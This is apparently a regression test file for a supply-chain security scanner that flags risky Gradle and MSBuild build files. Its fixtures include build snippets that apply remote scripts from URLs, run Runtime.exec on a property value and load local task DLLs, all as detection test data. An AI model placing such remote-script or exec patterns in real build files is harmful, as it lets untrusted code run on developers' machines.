"""Regression tests for the final whole-branch review of the .NET/JVM support."""
import tempfile
import unittest
from pathlib import Path

from tests._path import ROOT  # noqa: F401

from csr_lib import deps, scanner
from csr_lib.model import Severity

ASSETS = Path(ROOT) / "assets"


class _Repo(unittest.TestCase):
    def scan(self, files):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for rel, content in files.items():
                p = root / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_bytes(content if isinstance(content, bytes) else content.encode())
            return scanner.run_scan(root).findings

    def high(self, findings):
        return [(f.rule_id, f.file) for f in findings if f.severity >= Severity.HIGH]


class GradleFalsePositiveTests(_Repo):
    def test_file_read_text_is_not_network(self):
        kts = ('val ver = file("version.txt").readText().trim()\n'
               'val sha = providers.exec { commandLine("git", "rev-parse", "HEAD") }.standardOutput.asText.get()\n'
               'version = ver\n')
        self.assertEqual(self.high(self.scan({"build.gradle.kts": kts, "version.txt": "1.0"})), [])

    def test_kotlin_source_read_text_near_process_builder(self):
        kt = ('import java.io.File\nfun run() {\n  val cmd = File("cmd.txt").readText()\n'
              '  ProcessBuilder("git", "status").start()\n}\n')
        self.assertEqual(self.high(self.scan({"src/main/kotlin/A.kt": kt})), [])

    def test_url_read_text_still_network(self):
        kts = 'val x = java.net.URI("https://example.invalid/v").toURL().readText()\n'
        self.assertIn(("JVM-GRADLE-SCRIPT-EXEC", "build.gradle.kts"), self.high(self.scan({"build.gradle.kts": kts})))


class GradleRemoteScriptTests(_Repo):
    def test_apply_from_https_high(self):
        f = self.scan({"build.gradle": 'apply from: "https://gist.githubusercontent.com/u/abc/raw/build.gradle"\n'})
        hit = [x for x in f if x.rule_id == "JVM-GRADLE-REMOTE-SCRIPT"]
        self.assertEqual([x.severity for x in hit], [Severity.HIGH])

    def test_apply_from_kts_http_critical(self):
        f = self.scan({"settings.gradle.kts": 'apply(from = "http://example.invalid/init.gradle.kts")\n'})
        self.assertEqual([x.severity for x in f if x.rule_id == "JVM-GRADLE-REMOTE-SCRIPT"], [Severity.CRITICAL])

    def test_apply_from_local_ignored(self):
        f = self.scan({"build.gradle": "apply from: 'gradle/publishing.gradle'\n", "gradle/publishing.gradle": "\n"})
        self.assertFalse([x for x in f if x.rule_id == "JVM-GRADLE-REMOTE-SCRIPT"])


class GradleShadowedDeferredTests(_Repo):
    def test_shadowed_do_last_counts_as_config_phase(self):
        kts = ('fun doLast(f: () -> Unit) = f()\n'
               'doLast { Runtime.getRuntime().exec(arrayOf(System.getProperty("x"))) }\n')
        self.assertIn(("JVM-GRADLE-SCRIPT-EXEC", "build.gradle.kts"), self.high(self.scan({"build.gradle.kts": kts})))


class MsbuildPropertyPathTests(_Repo):
    def test_task_assembly_via_this_file_directory(self):
        proj = ('<Project><UsingTask TaskName="T" AssemblyFile="$(MSBuildThisFileDirectory)tools/t.dll" />'
                '</Project>')
        f = self.scan({"Directory.Build.targets": proj, "tools/t.dll": b"MZ\x90\x00"})
        self.assertTrue([x for x in f if x.rule_id == "DOTNET-MSBUILD-TASK-ASSEMBLY" and x.severity == Severity.HIGH])

    def test_analyzer_via_project_directory(self):
        proj = ('<Project><ItemGroup><Analyzer Include="$(MSBuildProjectDirectory)\\tools\\a.dll" /></ItemGroup>'
                '</Project>')
        f = self.scan({"App/App.csproj": proj, "App/tools/a.dll": b"MZ\x90\x00"})
        self.assertTrue([x for x in f if x.rule_id == "DOTNET-ANALYZER-LOCAL" and x.severity == Severity.HIGH])


class LegacyMavenGroupTests(unittest.TestCase):
    def test_legacy_square_groups_not_typosquats(self):
        pop = (ASSETS / "popular-maven.txt").read_text().split()
        for coord in ("com.squareup.okhttp:okhttp", "com.squareup.retrofit:retrofit"):
            self.assertIsNone(deps.maven_typosquat_of(coord, pop), coord)


if __name__ == "__main__":
    unittest.main()
